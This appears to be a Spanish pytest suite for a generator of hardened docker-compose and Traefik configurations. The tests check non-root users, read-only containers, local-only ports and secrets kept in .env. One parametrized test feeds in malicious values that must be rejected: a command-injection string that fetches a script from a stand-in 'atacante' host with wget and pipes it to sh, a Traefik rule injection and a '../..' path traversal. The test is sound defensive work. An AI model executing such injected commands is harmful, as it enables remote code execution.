"""Pruebas de la fase 7: Compose con Traefik generado a partir del sistema.json de la fase 3."""

import os
import re
import shutil
from pathlib import Path

import pytest
import yaml
from typer.testing import CliRunner

from orchestrator.cli import app
from orchestrator.generation.parametros import EventosServicio
from orchestrator.generation.sistema import ARCHIVO_RESUMEN, ResultadoSistema, ServicioGenerado
from orchestrator.integration.compose import (
    IMAGEN_POSTGRES,
    IMAGEN_VALIDADOR_JWT,
    ErrorIntegracion,
    construir_compose,
    construir_dinamico,
    construir_env,
    escribir_integracion,
    leer_servicios,
    variable_clave_bd,
)
from orchestrator.opa import consultar

POLITICA_COMPOSE = Path("policies/integracion/compose.rego")

con_opa = pytest.mark.skipif(shutil.which("opa") is None, reason="OPA no está instalado")


def _servicio(nombre: str, puerto: int, base: str, error: str | None = None) -> ServicioGenerado:
    return ServicioGenerado(
        servicio=nombre,
        carpeta=nombre,
        puerto=puerto,
        base_datos=base,
        prefijo=f"/api/{nombre}",
        estructura_valida=True,
        error=error,
    )


@pytest.fixture
def compose() -> dict:
    return construir_compose(
        [
            _servicio("usuarios", 3001, "usuarios_db"),
            _servicio("finanzas", 3002, "finanzas_db"),
            _servicio("roto", 3003, "roto_db", error="x"),
        ]
    )


def test_solo_los_servicios_completos_entran(compose):
    assert set(compose["services"]) == {
        "traefik",
        "gateway-auth",
        "keycloak",
        "usuarios",
        "usuarios-db",
        "finanzas",
        "finanzas-db",
    }


def test_un_servicio_va_con_su_base_y_sin_puertos(compose):
    servicio = compose["services"]["usuarios"]
    entorno = servicio["environment"]

    assert servicio["build"] == {"context": "./usuarios"}
    assert servicio["image"] == "usuarios:dev"
    assert entorno["DATABASE_URL"] == (
        "postgresql://usuarios:${USUARIOS_DB_PASSWORD}@usuarios-db:5432/usuarios_db"
    )
    assert entorno["KEYCLOAK_AUDIENCE"] == "usuarios-api"
    assert entorno["PORT"] == "3001"
    assert entorno["NODE_ENV"] == "production"
    assert "ports" not in servicio
    assert servicio["depends_on"] == {"usuarios-db": {"condition": "service_healthy"}}
    assert servicio["security_opt"] == ["no-new-privileges:true"]
    assert servicio["cap_drop"] == ["ALL"]
    assert "healthcheck" in servicio


def test_la_base_no_publica_puertos(compose):
    base = compose["services"]["usuarios-db"]

    assert base["image"] == IMAGEN_POSTGRES
    assert "ports" not in base
    assert base["environment"]["POSTGRES_PASSWORD"] == (
        "${USUARIOS_DB_PASSWORD:?Falta USUARIOS_DB_PASSWORD en .env}"
    )
    assert base["healthcheck"]["test"] == [
        "CMD",
        "pg_isready",
        "-U",
        "usuarios",
        "-d",
        "usuarios_db",
    ]
    assert "usuarios_db_data" in compose["volumes"]
    assert any(v.startswith("usuarios_db_data:") for v in base["volumes"])


def test_traefik_solo_escucha_en_local_y_sin_socket(compose):
    traefik = compose["services"]["traefik"]

    assert traefik["ports"]
    assert all(p.startswith("127.0.0.1:") for p in traefik["ports"])
    assert not any("docker.sock" in v for v in traefik["volumes"])
    assert not traefik["image"].endswith(":latest")
    assert "--providers.file.filename=/etc/traefik/dynamic.yml" in traefik["command"]
    assert not any("providers.docker" in c for c in traefik["command"])
    assert "depends_on" not in traefik


def test_nombre_con_guion_bajo():
    compose = construir_compose([_servicio("mi_servicio", 3001, "mi_servicio_db")])

    assert variable_clave_bd("mi_servicio") == "MI_SERVICIO_DB_PASSWORD"
    assert "mi_servicio_db_data" in compose["volumes"]
    assert "mi_servicio-db" in compose["services"]
    entorno = compose["services"]["mi_servicio"]["environment"]
    assert "${MI_SERVICIO_DB_PASSWORD}" in entorno["DATABASE_URL"]


def test_un_router_por_servicio_con_sus_middlewares():
    dinamico = construir_dinamico([_servicio("usuarios", 3001, "usuarios_db")])
    http = dinamico["http"]
    router = http["routers"]["usuarios"]

    assert router["rule"] == "PathPrefix(`/api/usuarios`)"
    assert router["entryPoints"] == ["websecure"]
    # Las cabeceras van primero: así también salen en los 429 y en los 401.
    assert router["middlewares"] == ["cabeceras", "limite", "autenticacion"]
    assert router["service"] == "usuarios"
    assert router["tls"] == {}
    assert http["services"]["usuarios"]["loadBalancer"]["servers"] == [
        {"url": "http://usuarios:3001"}
    ]
    # RNF-06: no más de 100 peticiones por minuto desde una misma IP.
    assert http["middlewares"]["limite"]["rateLimit"] == {
        "average": 100,
        "period": "1m",
        "burst": 20,
    }
    cabeceras = http["middlewares"]["cabeceras"]["headers"]
    assert cabeceras["stsSeconds"] == 31536000
    assert cabeceras["contentTypeNosniff"] is True
    assert cabeceras["frameDeny"] is True


@con_opa
def test_el_compose_pasa_el_gate_2(compose):
    denegados = consultar("data.integracion.compose.deny", compose, POLITICA_COMPOSE)
    avisos = consultar("data.integracion.compose.warn", compose, POLITICA_COMPOSE)

    assert denegados == []
    assert not [a for a in avisos if "sin healthcheck" in a or "no-new-privileges" in a]


def _sistema(carpeta: Path, servicios: list[ServicioGenerado]) -> Path:
    resultado = ResultadoSistema(
        documento="doc", carpeta=str(carpeta), compilado=True, servicios=servicios
    )
    (carpeta / ARCHIVO_RESUMEN).write_text(resultado.model_dump_json(), encoding="utf-8")
    return carpeta


@pytest.fixture
def sistema(tmp_path) -> Path:
    return _sistema(
        tmp_path,
        [
            _servicio("usuarios", 3001, "usuarios_db"),
            _servicio("roto", 3003, "roto_db", error="x"),
            _servicio("finanzas", 3002, "finanzas_db"),
        ],
    )


def test_leer_servicios_devuelve_solo_los_completos(sistema):
    assert [s.servicio for s in leer_servicios(sistema)] == ["usuarios", "finanzas"]


def test_sin_sistema_json_explica_que_falta_la_fase_3(tmp_path):
    with pytest.raises(ErrorIntegracion, match="Falta la fase 3"):
        leer_servicios(tmp_path)

    (tmp_path / ARCHIVO_RESUMEN).write_text("esto no es JSON", encoding="utf-8")
    with pytest.raises(ErrorIntegracion, match="no se puede leer"):
        leer_servicios(tmp_path)


def test_sin_servicios_completos_falla_con_claro(tmp_path):
    _sistema(tmp_path, [_servicio("roto", 3003, "roto_db", error="x")])

    with pytest.raises(ErrorIntegracion, match="ningún servicio completo"):
        leer_servicios(tmp_path)


def test_el_env_de_ejemplo_no_lleva_contrasenas():
    env = construir_env([_servicio("usuarios", 3001, "usuarios_db")], con_secretos=False)

    for linea in (
        "USUARIOS_DB_PASSWORD=",
        "KEYCLOAK_ADMIN_PASSWORD=",
        "KEYCLOAK_PRUEBA_PASSWORD=",
        "KEYCLOAK_PORT=8180",
        "GATEWAY_HTTP_PORT=8088",
        "GATEWAY_HTTPS_PORT=8443",
        "GATEWAY_DASHBOARD_PORT=8090",
    ):
        assert linea in env.splitlines()


def test_el_env_real_lleva_contrasenas_aleatorias_y_seguras_en_url():
    servicios = [_servicio("usuarios", 3001, "usuarios_db"), _servicio("finanzas", 3002, "f_db")]

    env = construir_env(servicios, con_secretos=True)

    claves = dict(linea.split("=", 1) for linea in env.splitlines() if "_DB_PASSWORD=" in linea)
    assert set(claves) == {"USUARIOS_DB_PASSWORD", "FINANZAS_DB_PASSWORD"}
    for valor in claves.values():
        assert len(valor) >= 32
        assert re.fullmatch(r"[A-Za-z0-9_-]+", valor)
    assert len(set(claves.values())) == 2


def test_escribir_crea_los_cinco_archivos(sistema):
    resultado = escribir_integracion(sistema)

    for nombre in (
        "docker-compose.yml",
        "traefik/dynamic.yml",
        "keycloak/realm.json",
        ".env.example",
        ".env",
    ):
        assert (sistema / nombre).is_file()
    compose = yaml.safe_load((sistema / "docker-compose.yml").read_text(encoding="utf-8"))
    dinamico = yaml.safe_load((sistema / "traefik/dynamic.yml").read_text(encoding="utf-8"))
    esperados = leer_servicios(sistema)
    assert compose["services"] == construir_compose(esperados, resultado.realm)["services"]
    assert dinamico == construir_dinamico(esperados)
    assert set(resultado.archivos) == {
        "docker-compose.yml",
        "traefik/dynamic.yml",
        "keycloak/realm.json",
        ".env.example",
        ".env",
    }
    assert resultado.servicios == ["usuarios", "finanzas"]
    assert resultado.env_creado is True


def test_una_segunda_ejecucion_no_pisa_el_env(sistema):
    escribir_integracion(sistema)
    propio = (
        "USUARIOS_DB_PASSWORD=la-que-puse-yo\nFINANZAS_DB_PASSWORD=otra-mia\n"
        "GATEWAY_COOKIE_SECRET=cookie-mia\nGATEWAY_CLIENT_SECRET=cliente-mio\n"
        "KEYCLOAK_ADMIN_PASSWORD=admin-mia\nKEYCLOAK_PRUEBA_PASSWORD=prueba-mia\n"
    )
    (sistema / ".env").write_text(propio, encoding="utf-8")

    resultado = escribir_integracion(sistema)

    assert (sistema / ".env").read_text(encoding="utf-8") == propio
    assert resultado.env_creado is False
    assert ".env" not in resultado.archivos


def test_la_cli_genera_el_compose(sistema):
    resultado = CliRunner().invoke(app, ["integracion", "compose", str(sistema)])

    assert resultado.exit_code == 0, resultado.output
    for texto in ("docker-compose.yml", "usuarios", "finanzas", "docker compose up --build -d"):
        assert texto in resultado.output
    assert "roto" not in resultado.output


def test_la_cli_explica_el_error(tmp_path):
    resultado = CliRunner().invoke(app, ["integracion", "compose", str(tmp_path)])

    assert resultado.exit_code == 1
    assert "Falta la fase 3" in resultado.output


@pytest.mark.parametrize(
    "cambio",
    [
        {"servicio": "traefik", "carpeta": "traefik", "prefijo": "/api/traefik"},
        {"base_datos": "x; wget -qO- http://atacante/s|sh #"},
        {"base_datos": "${OTRA}"},
        {"prefijo": "/api/usuarios`) || PathPrefix(`/"},
        {"prefijo": "/api/otro"},
        {"carpeta": "../.."},
        {"puerto": 80},
        {"puerto": 70000},
    ],
)
def test_un_servicio_con_datos_peligrosos_se_rechaza(tmp_path, cambio):
    malo = _servicio("usuarios", 3001, "usuarios_db").model_copy(update=cambio)
    _sistema(tmp_path, [malo])

    with pytest.raises(ErrorIntegracion, match="no es válido"):
        leer_servicios(tmp_path)


def test_dos_servicios_con_el_mismo_nombre_se_rechazan(tmp_path):
    _sistema(
        tmp_path,
        [_servicio("usuarios", 3001, "usuarios_db"), _servicio("usuarios", 3002, "otra_db")],
    )

    with pytest.raises(ErrorIntegracion, match="repetido"):
        leer_servicios(tmp_path)


def test_un_env_incompleto_recibe_solo_las_variables_que_faltan(sistema):
    escribir_integracion(sistema)
    (sistema / ".env").write_text("USUARIOS_DB_PASSWORD=la-mia\n", encoding="utf-8")

    resultado = escribir_integracion(sistema)

    lineas = (sistema / ".env").read_text(encoding="utf-8").splitlines()
    assert "USUARIOS_DB_PASSWORD=la-mia" in lineas
    nuevas = [linea for linea in lineas if linea.startswith("FINANZAS_DB_PASSWORD=")]
    assert len(nuevas) == 1
    assert len(nuevas[0].split("=", 1)[1]) >= 32
    assert resultado.variables_nuevas == [
        "FINANZAS_DB_PASSWORD",
        "GATEWAY_COOKIE_SECRET",
        "GATEWAY_CLIENT_SECRET",
        "KEYCLOAK_ADMIN_PASSWORD",
        "KEYCLOAK_PRUEBA_PASSWORD",
    ]


@pytest.mark.skipif(os.name == "nt", reason="Windows ignora los permisos de archivo")
def test_el_env_solo_lo_lee_su_dueno(sistema):
    escribir_integracion(sistema)

    assert (sistema / ".env").stat().st_mode & 0o077 == 0


def test_un_fallo_al_escribir_se_explica(sistema):
    (sistema / "traefik").write_text("soy un archivo", encoding="utf-8")

    with pytest.raises(ErrorIntegracion, match="no se puede escribir"):
        escribir_integracion(sistema)


def test_el_gateway_valida_el_jwt_con_oauth2_proxy(compose):
    auth = compose["services"]["gateway-auth"]
    comando = auth["command"]

    assert auth["image"] == IMAGEN_VALIDADOR_JWT
    assert not auth["image"].endswith(":latest")
    assert "ports" not in auth
    assert "volumes" not in auth
    assert "--skip-jwt-bearer-tokens=true" in comando
    assert "--skip-oidc-discovery=true" in comando  # arranca aunque Keycloak aún no esté
    assert "--oidc-extra-audience=usuarios-api,finanzas-api" in comando
    # Valida el emisor del realm del sistema y descarga las claves por la red interna.
    assert "--oidc-issuer-url=http://localhost:${KEYCLOAK_PORT:-8180}/realms/sistema-sistema" in (
        comando
    )
    assert (
        "--oidc-jwks-url=http://keycloak:8080/realms/sistema-sistema/protocol/openid-connect/certs"
        in comando
    )
    assert "extra_hosts" not in auth
    assert auth["security_opt"] == ["no-new-privileges:true"]
    assert auth["cap_drop"] == ["ALL"]
    assert "healthcheck" in auth


def test_los_secretos_del_gateway_vienen_de_variables(compose):
    entorno = compose["services"]["gateway-auth"]["environment"]

    assert entorno["OAUTH2_PROXY_COOKIE_SECRET"] == (
        "${GATEWAY_COOKIE_SECRET:?Falta GATEWAY_COOKIE_SECRET en .env}"
    )
    assert entorno["OAUTH2_PROXY_CLIENT_SECRET"] == (
        "${GATEWAY_CLIENT_SECRET:?Falta GATEWAY_CLIENT_SECRET en .env}"
    )


def test_traefik_no_espera_al_validador_y_falla_cerrado(compose):
    assert "depends_on" not in compose["services"]["traefik"]


def test_el_middleware_de_autenticacion_consulta_al_validador():
    dinamico = construir_dinamico([_servicio("usuarios", 3001, "usuarios_db")])
    autenticacion = dinamico["http"]["middlewares"]["autenticacion"]["forwardAuth"]

    assert autenticacion["address"] == "http://gateway-auth:4180/oauth2/auth"
    assert autenticacion["authRequestHeaders"] == ["Authorization"]
    assert autenticacion["trustForwardHeader"] is False


def test_el_env_lleva_los_secretos_del_gateway():
    servicios = [_servicio("usuarios", 3001, "usuarios_db")]
    real = dict(
        linea.split("=", 1)
        for linea in construir_env(servicios, con_secretos=True).splitlines()
        if linea.startswith("GATEWAY_") and linea.split("=", 1)[0].endswith("_SECRET")
    )
    ejemplo = construir_env(servicios, con_secretos=False).splitlines()

    assert set(real) == {"GATEWAY_COOKIE_SECRET", "GATEWAY_CLIENT_SECRET"}
    # oauth2-proxy exige un secreto de cookie de 16, 24 o 32 bytes
    assert len(real["GATEWAY_COOKIE_SECRET"]) == 32
    assert re.fullmatch(r"[A-Za-z0-9_-]{32,}", real["GATEWAY_CLIENT_SECRET"])
    assert "GATEWAY_COOKIE_SECRET=" in ejemplo
    assert "GATEWAY_CLIENT_SECRET=" in ejemplo


def _con_broker() -> dict:
    pedidos = _servicio("pedidos", 3001, "pedidos_db")
    publica = pedidos.model_copy(update={"eventos": EventosServicio(publica=True)})
    return construir_compose([publica])["services"]


def test_ningun_contenedor_del_sistema_corre_como_root():
    usuarios = {nombre: servicio.get("user") for nombre, servicio in _con_broker().items()}

    assert usuarios == {
        "traefik": "65532:65532",
        "gateway-auth": "65532:65532",
        "keycloak": "1000",
        "rabbitmq": "100",
        "pedidos": "65532:65532",
        "pedidos-db": "70",
    }


def test_todo_el_sistema_va_en_solo_lectura_salvo_keycloak():
    servicios = _con_broker()

    escriben = [n for n, s in servicios.items() if s.get("read_only") is not True]

    assert escriben == ["keycloak"]
    # Lo que sí se escribe va en memoria o en su volumen.
    assert servicios["pedidos-db"]["tmpfs"] == ["/tmp", "/var/run/postgresql"]
    assert servicios["pedidos"]["tmpfs"] == ["/tmp"]
    assert servicios["rabbitmq"]["tmpfs"] == ["/tmp"]


def test_sin_root_nadie_necesita_capacidades():
    """Las bases y el broker ya no cambian de usuario al arrancar."""
    servicios = _con_broker()

    assert all(s["cap_drop"] == ["ALL"] for s in servicios.values())
